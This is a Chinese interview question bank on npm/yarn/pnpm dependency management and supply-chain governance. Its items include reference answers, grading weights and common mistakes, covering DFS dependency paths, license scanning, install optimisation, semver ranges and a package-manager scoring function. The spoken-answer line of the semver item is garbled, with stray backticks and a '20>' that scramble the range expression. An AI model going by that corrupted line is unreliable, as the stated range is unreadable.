给定一个简化的 lockfile 依赖图，请用 JavaScript/TypeScript 手写一个函数 `findDependencyPaths(graph, target)`，返回从根节点到目标包的所有路径。

~~~js
const graph = {
  name: "app",
  version: "1.0.0",
  dependencies: [
    { name: "A", version: "1.0.0", dependencies: [
      { name: "lodash", version: "4.17.21", dependencies: [] }
    ]},
    { name: "B", version: "1.0.0", dependencies: [
      { name: "lodash", version: "4.17.21", dependencies: [] }
    ]}
  ]
};

// 期望输出：
// [
//   ["app@1.0.0", "A@1.0.0", "lodash@4.17.21"],
//   ["app@1.0.0", "B@1.0.0", "lodash@4.17.21"]
// ]
~~~

**参考答案**：

### 实现（DFS + 回溯，防循环依赖）

```js
function findDependencyPaths(graph, targetName) {
  const results = [];
  const stack = [];        // 当前路径（label 数组）
  const onPath = new Set(); // 当前路径上的节点，防止循环依赖死循环

  function dfs(node) {
    const label = `${node.name}@${node.version}`;
    if (onPath.has(label)) return; // 循环依赖：沿该分支不再深入
    onPath.add(label);
    stack.push(label);

    if (node.name === targetName) {
      results.push([...stack]); // 拷贝路径，避免被后续回溯污染
    }
    for (const dep of node.dependencies || []) {
      dfs(dep);
    }

    stack.pop();
    onPath.delete(label);
  }

  dfs(graph);
  return results;
}
```

运行题目给定数据：

```js
const graph = {
  name: "app", version: "1.0.0",
  dependencies: [
    { name: "A", version: "1.0.0", dependencies: [
      { name: "lodash", version: "4.17.21", dependencies: [] }
    ]},
    { name: "B", version: "1.0.0", dependencies: [
      { name: "lodash", version: "4.17.21", dependencies: [] }
    ]}
  ]
};
console.log(findDependencyPaths(graph, "lodash"));
// [
//   ["app@1.0.0", "A@1.0.0", "lodash@4.17.21"],
//   ["app@1.0.0", "B@1.0.0", "lodash@4.17.21"]
// ]
```

### 关键实现点

- 路径要拷贝：`results.push(stack)` 是引用，回溯后所有结果指向同一个被清空的数组，必须 `[...stack]`。
- 回溯要对称：递归返回前 `stack.pop()` 并从 `onPath` 移除，否则兄弟分支的路径会互相污染。
- `dependencies || []` 兜底：叶子节点可能没有该字段。
- 循环依赖：用"当前路径集合"（而非全局 visited）判定——全局 visited 会漏掉"经不同路径到达同一节点"的合法结果。

### 复杂度

- 时间 O(N)，N 为依赖树节点数（退化为链时递归深度即 N）。
- 空间 O(H × L)，H 为树高（递归栈 + onPath），L 为结果路径数；结果集本身不算额外开销。

### 扩展方向

- 统计目标包的引入次数、按直接依赖分组——`pnpm why` 的输出形态。
- 真实 lockfile 场景：节点按 `name@version` 区分（同名不同版本是不同节点），并需处理 peerDependencies、workspace 链接与嵌套依赖图。
- 树特别深时（数万节点）改显式栈迭代，避免调用栈溢出。


**评分维度**：
- 能写出正确的 DFS 递归或迭代实现（40%）
- 能处理路径复制与回溯（25%）
- 能分析时间/空间复杂度（15%）
- 能提到循环依赖、版本去重等扩展（20%）

**常见错误**：

- `results.push(currentPath)` 不做拷贝：所有结果引用同一数组，回溯结束后全部变成空数组或最后一条路径的重复。
- 漏写回溯 `pop()`：路径里混入兄弟分支节点，输出类似 `app → A → lodash → B → lodash` 的假路径。
- 用全局 visited Set 防循环：会把"经 A 和经 B 到达 lodash"的第二条合法路径误杀。
- `for...of node.dependencies` 不兜底 undefined：遇到叶子节点直接 TypeError。


**延伸追问**：
- 如果依赖图存在循环依赖，如何修改函数避免死循环？
- 如何在这个基础上统计某个包被引用了多少次、由哪些直接依赖引入？

**参考资源**：
- [pnpm - why](https://pnpm.io/cli/why)
- [npm Docs - npm ls](https://docs.npmjs.com/cli/v10/commands/npm-ls)
- [MDN - Recursion](https://developer.mozilla.org/en-US/docs/Glossary/Recursion)

**口头回答版**：
> 用 DFS 遍历依赖树，维护一个 currentPath，访问节点时 push，回溯时 pop。当节点名等于 target 时，把 currentPath 的拷贝加入结果。时间复杂度 O(N)，空间复杂度 O(H)。真实工具如 pnpm why 也是类似原理，只是还要处理循环依赖、peerDependencies、workspace 等复杂情况。

---

<a id="FB-23-FS-P-018"></a>
### FB-23-FS-P-018：license-checker 等工具如何扫描 node_modules 并识别许可证冲突？

**题型**：框架原理题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：许可证合规、结构对比
**出现频率**：中频
**预计回答时长**：7-10 分钟

**题目描述**：
请解释许可证扫描工具（如 `license-checker`、`pnpm licenses list`、`trivy`）的基本实现原理，并说明它们如何识别许可证冲突。

**参考答案**：

### 扫描流程

1. 构建依赖清单：
   - `license-checker`：遍历 node_modules，逐包读取 package.json（因此必须先完成安装）。
   - `pnpm licenses list`：直接解析 `pnpm-lock.yaml`，不读 node_modules，速度快一个量级。
   - trivy/syft/cdxgen：以 lockfile、文件系统或容器镜像为输入，可同时产出 SBOM。
2. 提取许可证：优先读 `license` 字段（应为 SPDX 表达式）；兼容老格式 `licenses` 数组；字段缺失或写 `SEE LICENSE IN ...` 时，回退读取包根目录的 LICENSE/COPYING 文件全文，用文本相似度算法归类到最接近的 SPDX ID；仍无法判定的标 UNKNOWN。
3. 标准化：非标准写法（`Apache 2.0`、`MIT License`、`(MIT OR Apache-2.0)`）统一解析为 SPDX 表达式，双许可证按 OR/AND 语义建模。

### 冲突识别逻辑

工具本身不做法律判断，而是把标准化结果与企业策略比对：

- 允许清单：MIT、ISC、BSD-2/3-Clause、Apache-2.0（注意 Apache-2.0 与 GPL-2.0 不兼容，组合使用需评估）。
- 禁止清单：GPL-3.0、AGPL-3.0、SSPL、UNKNOWN——对"以 SaaS/分发形态交付"的前端产物通常直接阻断。
- 条件清单：LGPL/MPL-2.0，需确认使用方式（动态链接/仅构建期使用/是否修改源码）后人工放行。
- 双许可证：`(MIT OR GPL-3.0)` 取允许分支并记录选择，而不是按包含 GPL 拦截。

冲突高发区在**传递依赖**：直接依赖全是 MIT，第三层依赖里藏一个 GPL，必须全树扫描才能发现。

### 工具对比

| 工具 | 数据源 | 特点 |
|------|--------|------|
| license-checker | node_modules | 老牌简单，慢，需先安装 |
| pnpm licenses list | pnpm-lock.yaml | 快，无需安装，信息粒度较粗 |
| trivy | lockfile/镜像 | 许可证 + CVE 一体 |
| fossa / snyk | 多语言 + 云服务 | 策略管理、审批流、报告完善 |

### 落地要点

- CI 门禁：禁止清单命中即失败；UNKNOWN 进人工审批队列。
- 内部包：强制写标准 SPDX 字段；标 `"UNLICENSED"` 的私有包走白名单豁免而非误杀。
- 扫描结果导出 SPDX/CycloneDX 随产物归档，供法务与客户审计。


**评分维度**：
- 能说明扫描工具读取 lockfile/package.json/LICENSE 的流程（30%）
- 能解释许可证标准化与 SPDX 表达式解析（25%）
- 能说明允许/禁止/条件清单的冲突判定逻辑（25%）
- 能对比不同工具并给出最佳实践（20%）

**常见错误**：

- 以为扫描就是读 `license` 字段：遇到 `licenses` 数组、缺失字段或 `SEE LICENSE IN ...` 就整批误判 UNKNOWN，必须做 LICENSE 文件全文识别兜底。
- 只扫直接依赖：copyleft 问题最爱藏在第三、四层传递依赖里。
- 用字符串相等比对许可证：`Apache 2.0`（非 SPDX 写法）、`MIT OR Apache-2.0`（缺括号）直接漏判，必须上 SPDX 表达式解析。
- 把 `(MIT OR Apache-2.0)` 按"含 Apache"或"未知"误杀：OR 是二选一，应取企业允许的分支并记录，而不是拦截。


**延伸追问**：
- 如果某个依赖的 license 字段是 `"UNLICENSED"`，但实际仓库是 MIT，应如何处理？
- 如何处理 dual license 包，确保企业选择的许可证分支被记录？

**参考资源**：
- [license-checker](https://github.com/davglass/license-checker)
- [pnpm - licenses list](https://pnpm.io/cli/licenses)
- [SPDX](https://spdx.dev/)

**口头回答版**：
> 许可证扫描工具先解析 lockfile 或遍历 node_modules，读每个包的 package.json 里的 license 字段，缺失时读 LICENSE 文件，再用 SPDX 标准化。然后和企业策略比对，MIT/Apache 一般允许，GPL/AGPL/未知禁止，LGPL/MPL 要评估。不同工具有差异，license-checker 靠 node_modules，pnpm licenses list 直接解析 lockfile，trivy 还能同时扫 CVE。CI 要集成门禁，未知许可证要审批。

---

<a id="FB-23-SS-P-001"></a>
### FB-23-SS-P-001：如何优化大型 Monorepo 的 npm install / pnpm install 流程？

**题型**：软技能题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：安装流程、依赖隔离
**出现频率**：高频
**预计回答时长**：7-10 分钟

**题目描述**：
一个包含 30+ 子包的 pnpm Monorepo，本地 `pnpm install` 经常超过 10 分钟，CI 安装也占用大量时间。请结合你的实践经验，说明安装流程的优化方案。

**参考答案**：

方法论是先测量再优化：把 install 拆解成解析、下载、链接、脚本四个阶段，数据指向哪里就治哪里，不要凭感觉调参数。

### 定位

- `pnpm install --reporter=ndjson` 落日志，统计各阶段耗时占比：解析慢查依赖图，下载慢查网络，脚本慢查 postinstall。
- `pnpm why <核心包>` + 统计 `pnpm-lock.yaml` 中同名包的版本数：判断是否存在版本碎片与 peer 组合膨胀（`.pnpm` 下大量 `pkg@ver(peerX@a)(peerY@b)` 变体）。
- 对比 CI 与本地耗时：CI 慢得多通常是 store 缓存没配好；本地慢通常是首次解析或磁盘 I/O。

### 优化手段

1. 缓存层：
   - 本地与 CI 共用 pnpm 全局 store 的缓存策略；CI 以 lockfile 哈希为 key 缓存 store 目录（不要缓存整个 node_modules，链接结构不可靠）。
   - 全部流量走企业代理 registry， tarball 就近命中。
2. 解析层：
   - 统一公共依赖版本：Monorepo 用 catalogs，跨包冲突用 `pnpm.overrides` 收敛；开启 `dedupe-peer-dependents` 合并 peer 组合。
   - 定期 `pnpm dedupe`，把可合并的版本收拢，lockfile 变小解析自然快。
3. 范围层：
   - CI 只装需要的子集：`pnpm --filter @scope/app... install`（含依赖闭包）。
   - 生产构建 `pnpm install --prod`，跳过整个 devDependencies 子树。
4. 脚本层：CI 默认 `--ignore-scripts`，`onlyBuiltDependencies` 白名单放行原生模块——一个 node-gyp 编译就能吃掉几分钟。
5. 环境层：全团队统一 pnpm 版本（`packageManager` 字段 + Corepack），避免不同版本反复重写 lockfile 格式触发全量重解析。

### 度量与运营

- 建立安装耗时基线：总时长、解析/下载/脚本分项、store 命中率进 CI 看板，超阈值告警。
- 依赖总数、单包版本数、lockfile 行数纳入月度体检；很少变更且独立的子包可评估拆仓，缩小解析域。


**评分维度**：
- 能使用工具和指标定位安装慢的原因（20%）
- 能从缓存、解析、安装范围、网络、脚本等角度提出优化（50%）
- 能结合 Monorepo 和 pnpm 特性说明（20%）
- 能给出监控指标和最佳实践（10%）

**常见错误**：

- 不看阶段数据就调 `network-concurrency`：大头往往在 peer 组合膨胀和 postinstall 脚本，网络参数调了也没用。
- CI 缓存整个 node_modules 而不是 pnpm store：node_modules 里是符号链接，跨机器恢复即坏，还白白浪费缓存上传时间。
- 本地开发也照抄 CI 的 `--frozen-lockfile`：改了 package.json 后装不上还抱怨工具难用——frozen 是 CI 语义，本地应正常解析。
- 优化完一次就收工，不装基线监控：两个季度后 peer 组合再次膨胀，安装时间悄悄回到 10 分钟。


**延伸追问**：
- `pnpm dedupe` 与 `pnpm install --resolution-only` 有什么区别？
- 如果某些子包很少变更，是否值得把它们拆出当前 Monorepo？

**参考资源**：
- [pnpm - install](https://pnpm.io/cli/install)
- [pnpm - dedupe](https://pnpm.io/cli/dedupe)
- [pnpm - onlyBuiltDependencies](https://pnpm.io/package_json#pnpmonlybuiltdependencies)

**口头回答版**：
> 先定位：用 reporter 看各阶段耗时，用 pnpm why 查版本冲突，看 lockfile 行数。优化方向包括：缓存 store、CI 用 lockfile hash 做缓存键；统一依赖版本，解决 peer 冲突，定期 dedupe；CI 生产构建用 --prod，只给变更子包安装；配企业代理和并发；CI 默认 ignore-scripts。还要监控安装时长、缓存命中率、lockfile 行数。

---

<a id="FB-23-CO-P-020"></a>
### FB-23-CO-P-020：node_modules 体积膨胀的原因及包管理器层面的优化原理

**题型**：概念题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包体积、SBOM
**出现频率**：中频
**预计回答时长**：7-10 分钟

**题目描述**：
现代前端项目的 node_modules 动辄上 GB，请分析体积膨胀的主要原因，并说明包管理器层面（npm/yarn/pnpm）分别如何优化磁盘占用。

**参考答案**：

### 膨胀的四个来源

1. 重复存储：传统方案每个项目一份 node_modules，100 个项目装同一个 React 就是 100 份拷贝；同一包多个版本再各自存一份完整副本。
2. 传递依赖爆炸：一个看似无害的直接依赖拉来几十上百个间接依赖（脚手架类项目轻松破千包）。
3. 包内冗余文件：未配 `files`/`.npmignore` 的包把测试、文档、源码、sourcemap、示例全量发布；平均每个包的有效代码只占体积一部分。
4. 平台二进制：esbuild、sharp、esbuild-sass 这类包为多平台预编译二进制，全量安装时白白下载用不到的架构。

### 包管理器层面的优化机制

| 方案 | 机制 | 磁盘效果 |
|------|------|---------|
| npm（v5+） | 扁平化 hoist + lockfile，兼容版本提升到顶层复用 | 一般，跨项目零复用 |
| yarn Classic | 同 npm，另有全局下载缓存（仍要解压复制） | 略好 |
| yarn Berry PnP | 依赖以 zip 存全局缓存，`.pnp.cjs` 映射，不产生 node_modules 副本 | 很好 |
| pnpm | 全局 content-addressable store + hard link，文件级复用 | 最优 |

### pnpm 的原理（重点）

- 全局 store 按**文件内容哈希**存储：任何项目、任何版本里内容相同的文件物理上只存一份。
- 安装是建链接不是复制：项目 `node_modules/.pnpm` 下的文件是指向 store 的 hard link（共享 inode，不占额外空间）；顶层 node_modules 是符号链接。跨项目、跨版本的复用都靠这一条。
- 严格依赖树只装声明的依赖，从入口上减少冗余。
- 配套维护命令：`pnpm store prune` 清理无引用文件，`pnpm dedupe` 收敛重复版本。

### 其他补充手段

- 发布侧：内部包配好 `files` 白名单，别把测试和文档发给全公司。
- 依赖侧：`depcheck` 清未使用依赖；对多平台二进制包用 `optionalDependencies` 分平台声明或装后裁剪。
- 镜像侧：Docker 多阶段构建，生产阶段只 COPY `--prod` 安装结果，node_modules 不进最终镜像层。


**评分维度**：
- 能分析重复安装、间接依赖、冗余文件、原生二进制等膨胀原因（35%）
- 能对比 npm/yarn/pnpm 的磁盘优化机制（30%）
- 能解释 pnpm 的 store + hard link 原理（20%）
- 能给出 dedupe、清理、瘦身等实践建议（15%）

**常见错误**：

- 把膨胀全归因于"依赖太多"：大头是跨项目重复副本、同包多版本和包内冗余文件，减依赖数量治不了本。
- 混淆 hard link 与 symlink 的作用：pnpm 省磁盘靠 hard link 共享 inode，symlink 只负责组织依赖可见性。
- 手动进 node_modules 删"看着没用"的文件：破坏依赖完整性；pnpm 下还会污染全局 store，殃及本机所有项目。
- 只在本地治理体积，Docker 镜像里照样打进几个 GB 的 dev 依赖和缓存层，产物镜像臃肿依旧。


**延伸追问**：
- 为什么 yarn Berry PnP 能显著减少磁盘占用，但对部分工具链兼容性较差？
- 在 Docker 构建中，如何利用 pnpm store 缓存进一步减小镜像体积？

**参考资源**：
- [pnpm - Motivation](https://pnpm.io/motivation)
- [Yarn - PnP](https://yarnpkg.com/features/pnp)
- [npm Docs - package.json files](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#files)

**口头回答版**：
> node_modules 体积大主要是每个项目重复安装、间接依赖爆炸、包里有很多测试文档冗余文件、还有多平台二进制。npm 和 yarn Classic 靠缓存和扁平化优化，yarn Berry PnP 用全局 zip 缓存，pnpm 用全局 store 加 hard link，同一份文件多项目共享，效果最好。还要定期 dedupe、prune store、发布包时用 files 字段瘦身、用 depcheck 清理未使用依赖。

---

<a id="FB-23-SD-R-031"></a>
### FB-23-SD-R-031：设计一个企业级前端依赖管理平台

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：依赖管理、前端工程化
**出现频率**：高频
**预计回答时长**：10-15 分钟

**题目描述**：
请设计一个企业级前端依赖管理平台，覆盖依赖引入、安全扫描、版本统一、发布审计等环节。要求支持 npm/yarn/pnpm 多种包管理器，并能与现有 CI/CD 流程集成。

**参考答案**：

平台定位：企业内部依赖的"统一入口与单一事实源"——谁在用、用的什么版本、有没有风险、该不该升级，一屏看清；治理动作（审批、阻断、修复）能直达 CI 与仓库。

### 系统架构

```text
门户（依赖搜索 / 审批工单 / 健康度看板）
   │
API 服务（项目注册、策略配置、报表）
   │
扫描引擎集群
 ├── lockfile 解析适配层（npm / yarn / pnpm 三格式）
 ├── CVE 扫描（OSV / NVD / 商业库）
 ├── 许可证扫描（SPDX 解析 + 企业策略）
 ├── 行为风险（安装脚本、网络/文件 API 静态特征）
 └── 重复与碎片检测（同包多版本、peer 冲突）
   │
元数据 + SBOM 存储（PostgreSQL + 对象存储）
   │
集成层：CI 插件 / CLI / 私有 registry 联动 / IM 通知
```

### 核心模块

1. 依赖接入：GitHub App/GitLab Webhook 自动发现仓库与 lockfile，支持三种 lockfile 格式归一成统一依赖图模型——适配层是做多管理器支持的关键抽象。
2. 引入审批：新增依赖自动开工单（用途、体积、许可证、维护度、替代品）；低风险自动通过，高风险路由安全团队；审批结论回写策略库。
3. 扫描与门禁：PR 阶段增量扫描（lockfile diff），结果评论到 PR；命中禁止许可证或未豁免 critical CVE 阻断合并；支持带过期时间的豁免单。
4. 版本统一：维护企业推荐版本清单；检测各仓库核心依赖版本偏差，一键生成 `overrides`/`resolutions` 配置或 Renovate group 规则。
5. 发布审计：每次发版生成 SBOM（CycloneDX），记录构建来源（CI run、commit、provenance），支持按产物版本反查完整依赖树。

### 落地节奏

- 一期：只读接入 + 扫描报表 + 漏洞看板，先让数据可见，不产生任何阻断。
- 二期：新增依赖审批 + PR 门禁（先告警后阻断，给团队适应期）。
- 三期：自动修复 PR、策略引擎、与私有 registry 准入联动，形成闭环。

### 度量

依赖总数、直接/传递依赖比、重复版本数、超 SLA 漏洞数、审批覆盖率、SBOM 生成率、修复 MTTR、各团队健康度评分。


**评分维度**：
- 能画出平台整体架构（25%）
- 能说明引入审批、扫描引擎、版本统一、发布审计四大模块（40%）
- 能说明 CI/CD 集成与多包管理器适配（20%）
- 能提出度量指标和落地策略（15%）

**常见错误**：

- 一期就做大而全：审批、门禁、自动修复全量上线，误报和 breaking change 把团队惹毛，平台被整体抵制下线。
- lockfile 解析只支持 package-lock.json：用 yarn/pnpm 的团队接不进来，"统一平台"第一天就名不副实。
- 扫描误报没有豁免入口和降噪迭代：告警一周后全员静音，真正的 critical 也被淹没。
- 平台与现有 CI、私有 registry、Renovate 各玩各的，形成新孤岛——治理价值取决于嵌入既有链路的深度，而不是另起炉灶。


**延伸追问**：
- 如何设计 lockfile 解析器抽象层，使其兼容 npm/yarn/pnpm 的差异？
- 如果扫描引擎依赖外部服务（如 Snyk API），如何保证 CI 稳定性？

**参考资源**：
- [OSV Schema](https://ossf.github.io/osv-schema/)
- [CycloneDX](https://cyclonedx.org/)
- [OpenSSF Scorecard](https://github.com/ossf/scorecard)

**口头回答版**：
> 企业级依赖管理平台要有前端门户、API、扫描引擎、元数据存储和 CI CLI。核心模块包括依赖引入审批、CVE/许可证/行为风险扫描、版本统一、发布审计和 SBOM。要抽象 lockfile 解析器兼容 npm/yarn/pnpm，CI 通过 CLI 或插件集成，PR 阶段自动扫描。度量指标包括依赖数、重复版本、CVE、MTTR 等。平台不要贪大，先从扫描和审批开始。

---

<a id="FB-23-CP-R-029"></a>
### FB-23-CP-R-029：结合 node_modules 结构与包管理器选型，谈谈实践经验

**题型**：综合开放题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、包管理器选型
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
在不同项目中，你可能遇到过 npm、yarn Classic、yarn Berry PnP、pnpm 等多种方案。请结合 `node_modules` 结构差异，谈谈包管理器选型的实践经验与决策依据。

**参考答案**：

### 结构差异一句话回顾

| 方案 | node_modules 形态 | 幽灵依赖 | 磁盘 | 兼容性 |
|------|------------------|---------|------|--------|
| npm v5+ | 部分扁平化 hoist | 易出现 | 大 | 最好 |
| yarn Classic | 扁平化 hoist | 易出现 | 较大 | 好 |
| yarn Berry PnP | 无 node_modules，zip 缓存 + .pnp.cjs | 无 | 小 | 需适配 |
| pnpm | 顶层软链 + .pnpm 严格树 + 全局 store hard link | 无 | 最小 | 较好（生态已成熟） |

### 决策依据（按权重排序的实战经验）

1. 仓库形态：单仓库小项目 npm 足够；Monorepo 直接上 pnpm——workspace 协议、`--filter`、严格隔离、磁盘复用全是刚需，npm/yarn Classic 在大 Monorepo 里 lockfile 冲突和磁盘占用会先失控。
2. 团队与生态兼容：评估链路上的"挑剔消费者"——Jest 的模块解析、React Native、老旧 webpack 插件、IDE。PnP 对这批工具的适配成本常被低估，POC 必须覆盖构建、测试、IDE、Docker 四类场景。
3. 治理能力：要求杜绝幽灵依赖、做严格审计的团队，pnpm 或 PnP 是结构性答案，靠 lint 在扁平化方案上补是事倍功半。
4. 迁移成本：已有 yarn Classic 的团队迁 pnpm 通常比迁 Berry PnP 平滑——心智模型（node_modules 还在）变化小，`pnpm import` 直接转换 lockfile。

### 迁移实践

- 先 PoC 一个中等复杂度仓库：关掉 `shamefully-hoist` 全量安装 + 构建 + 测试，把幽灵依赖一次性暴露并补声明，再评估推广。
- 过渡期允许混合：遗留项目留 npm，新项目统一 pnpm；用企业代理 registry 和统一 `.npmrc` 模板把多管理器的混乱降到最低，并设"何时收敛"的截止计划，避免长期双轨。
- CI 侧统一用 Corepack + `packageManager` 字段钉死版本，防止成员本地生成不同格式的 lockfile。

### 持续监控

安装时长、磁盘占用、lockfile 冲突次数、幽灵依赖新增数进月度看板；选型不是一次性决定，每 1-2 年随生态演进重估一次。


**评分维度**：
- 能清晰对比四种方案的 node_modules 结构差异（25%）
- 能从项目规模、团队熟悉度、工具链兼容性、安全需求等角度选型（35%）
- 能结合迁移和混合方案给出实践经验（25%）
- 能提出监控指标和最佳实践（15%）

**常见错误**：

- 拿安装速度 benchmark 当唯一选型依据：首次安装速度在 CI 有缓存后差异很小，幽灵依赖治理和 Monorepo 能力才决定长期成本。
- 迁 pnpm 后 `shamefully-hoist` 一直开着不收敛，幽灵依赖原样保留，还得出"pnpm 也不过如此"的错误结论。
- 不做 PoC 全量推 yarn PnP：Jest、IDE、Docker 一片报错后被迫回滚，团队对后续任何工具升级都产生抵触。
- 组织内 npm/yarn/pnpm 长期三轨并存：脚手架、CI 模板、审计脚本维护三套，选型节省的成本被工具链维护加倍还回去。


**延伸追问**：
- 如果团队已使用 yarn Classic，迁移到 pnpm 还是 yarn Berry PnP 更合适？
- 在 Docker 中，pnpm 的硬链接结构需要注意什么？

**参考资源**：
- [pnpm - Motivation](https://pnpm.io/motivation)
- [Yarn - Plug'n'Play](https://yarnpkg.com/features/pnp)
- [npm Docs - About npm](https://docs.npmjs.com/about-npm)

**口头回答版**：
> npm 和 yarn Classic 是扁平化 node_modules，容易产生幽灵依赖。yarn Berry PnP 没有传统 node_modules，用 zip 缓存和 .pnp.cjs 映射。pnpm 是严格依赖树加全局 store 和 hard link，最省磁盘也没有幽灵依赖。选型看项目规模、团队熟悉度、工具链兼容性和安全需求。小型项目 npm 够，大型 Monorepo 推荐 pnpm。迁移时要先 POC，关闭 shamefully-hoist 暴露幽灵依赖，统一组织内管理器减少混乱。

---

<a id="FB-23-CA-R-001"></a>
### FB-23-CA-R-001：分析以下 semver 范围解析代码的输出与原因

**题型**：代码分析题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：semver、dependencies
**出现频率**：低频
**预计回答时长**：10-15 分钟

**题目描述**：
给定如下代码：

~~~js
const semver = require("semver");

const ranges = [
  "^1.2.3",
  "~1.2.3",
  ">=1.2.3 <2.0.0",
  "^0.2.3"
];

const versions = [
  "1.2.3",
  "1.2.5",
  "1.3.0",
  "2.0.0",
  "0.2.4"
];

ranges.forEach(range => {
  const matched = versions.filter(v => semver.satisfies(v, range));
  console.log(`${range}: ${matched.join(", ")}`);
});
~~~

请写出输出结果，并解释 `^` 在 `0.x` 版本时的特殊行为。

**参考答案**：

### 输出结果（已用 npm 官方 semver@7 实测验证）

```text
^1.2.3: 1.2.3, 1.2.5, 1.3.0
~1.2.3: 1.2.3, 1.2.5
>=1.2.3 <2.0.0: 1.2.3, 1.2.5, 1.3.0
^0.2.3: 0.2.4
```

### 规则拆解

- `^1.2.3`：允许"不修改最左非零位"的更新，即 `>=1.2.3 <2.0.0`。`1.3.0` 匹配（minor 升级），`2.0.0` 不匹配（越过 major 边界）。
- `~1.2.3`：只允许 patch 级更新，即 `>=1.2.3 <1.3.0`，`1.3.0` 被排除。
- 显式范围 `>=1.2.3 <2.0.0`：与 `^1.2.3` 语义完全等价，输出一致。
- `^0.2.3`：0.x 特殊规则生效，退化为 `>=0.2.3 <0.3.0`，所以只匹配 `0.2.4`。

### `^` 在 0.x 下的特殊行为

SemVer 约定 0.x 为不稳定阶段："任何东西都可能随时变化"。npm 的 semver 实现把 `^` 的边界定在**最左非零位**：

- `^0.2.3` → `>=0.2.3 <0.3.0`（等效 `~0.2.3`）：0.2.x 的 minor 位被视为可能 breaking，只允许 patch。
- `^0.0.3` → 仅 `0.0.3`：连 patch 位都不放，等效精确锁定。
- 同理 `~0.2` 允许 `0.2.x`，`~0.2.3` 只允许 `0.2.x` 的 patch——`~` 的边界在"写到的最后一段"。

### 工程意义

- 对 0.x 依赖别指望 `^` 自动吃到 minor 新特性，升级 minor 要按潜在 breaking change 对待、手动发起。
- `^` 与显式范围等价的关系说明：lockfile 存在的价值正是把"范围"冻结成"确定版本"，让 `^` 的灵活只发生在人有意识更新的时刻。
- 面试加分点：能顺手写出 `semver.satisfies('1.3.0', '^1.2.3') === true`、`semver.satisfies('0.3.0', '^0.2.3') === false` 这类边界断言。


**评分维度**：
- 能正确写出输出结果（30%）
- 能解释 ^、~、显式范围的匹配规则（35%）
- 能说明 0.x 版本下 ^ 的特殊行为（25%）
- 能给出工程实践建议（10%）

**常见错误**：

- 认为 `^1.2.3` 能匹配 `2.0.0`：`^` 的边界是最左非零位，major 永远不可越。
- 认为 `^0.2.3` 能匹配 `0.3.0`：0.x 下 `^` 退化为只允许 patch，这是面试最高频的翻车点。
- 把 `~` 理解成"约等于/模糊匹配"：`~1.2`（写两段）允许 `>=1.2.0 <1.3.0`，`~1.2.3` 只允许 `<1.3.0` 的 patch，缺省段位会改变边界。
- 只会背规则不会验证：面试官追问 `semver.intersects('^1.2.3', '~1.2.0')` 之类边界问题时立刻露馅，平时应养成用 semver 包实测的习惯。


**延伸追问**：
- 如果 package.json 写 `^0.2.3`，lockfile 可能解析到什么版本？
- `semver.intersects("^1.2.3", "~1.2.0")` 的结果是 true 还是 false？

**参考资源**：
- [SemVer 官方规范](https://semver.org/lang/zh-CN/)
- [npm Docs - semver](https://docs.npmjs.com/cli/v10/using-npm/semver)
- [semver npm package](https://github.com/npm/node-semver)

**口头回答版**：
> ^1.2.3 匹配 >=1.2.3 `<2.0.0，所以是 1.2.3、1.2.5、1.3.0。~1.2.3 只匹配 patch，所以是 1.2.3、1.2.5。20>`=1.2.3 <2.0.0 和 ^1.2.3 一样。^0.2.3 特殊，0.x 被认为不稳定，^ 退化成 ~，只匹配 0.2.4。所以对 0.x 依赖不能指望 ^ 匹配到小版本升级。

---

<a id="FB-23-CD-R-001"></a>
### FB-23-CD-R-001：手写一个包管理器选型决策矩阵评分函数

**题型**：手写代码题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：决策矩阵、pnpm-lock.yaml
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
请用 JavaScript/TypeScript 手写一个函数 `evaluatePackageManager(options, weights)`，根据多个维度为 npm、yarn Classic、yarn Berry PnP、pnpm 打分，并返回推荐方案。

维度包括：安装速度、磁盘占用、Monorepo 支持、供应链安全、工具链兼容性。每个维度 1-5 分。

**参考答案**：

### 实现（已在 Node 20 实测，输出 pnpm 胜出）

```js
function evaluatePackageManager(scores, weights) {
  const totals = {};
  for (const [pm, dims] of Object.entries(scores)) {
    totals[pm] = 0;
    for (const [dim, score] of Object.entries(dims)) {
      totals[pm] += score * (weights[dim] ?? 0); // 缺失权重视为 0，不 NaN
    }
  }
  const ranked = Object.entries(totals).sort((a, b) => b[1] - a[1]);
  return { winner: ranked[0][0], ranked };
}

// 各维度 1-5 分，5 最优（评分示例，可按团队实测替换）
const scores = {
  npm:              { installSpeed: 3, diskUsage: 2, monorepo: 3, supplyChain: 2, compatibility: 5 },
  "yarn-classic":   { installSpeed: 4, diskUsage: 3, monorepo: 4, supplyChain: 3, compatibility: 4 },
  "yarn-berry-pnp": { installSpeed: 5, diskUsage: 4, monorepo: 4, supplyChain: 5, compatibility: 2 },
  pnpm:             { installSpeed: 5, diskUsage: 5, monorepo: 5, supplyChain: 5, compatibility: 4 },
};

const weights = { installSpeed: 0.2, diskUsage: 0.2, monorepo: 0.25, supplyChain: 0.25, compatibility: 0.1 };

const result = evaluatePackageManager(scores, weights);
console.log(result.winner); // pnpm
console.log(result.ranked.map(([k, v]) => `${k}=${v.toFixed(2)}`).join(", "));
// pnpm=4.90, yarn-berry-pnp=4.25, yarn-classic=3.55, npm=2.75
```

### 设计要点

- 权重外置：不同团队（初创 vs 金融合规）权重必然不同，写死就失去了决策矩阵的意义；权重和为 1 时总分天然落在 1-5 区间，可直接比较。
- 容错：`weights[dim] ?? 0` 保证新增评分维度不会污染总分为 NaN；生产版还应校验 score 在 1-5 之间、scores 各对象维度一致。
- 输出完整排名：只给 winner 无法回答"第二名差多少、权重稍微一变会不会翻盘"——这正是矩阵讨论中最有价值的部分。
- 布尔维度（如"是否必须 PnP"）建议做成硬约束前置过滤，而不是折算成分数稀释到加权里。

### 复杂度

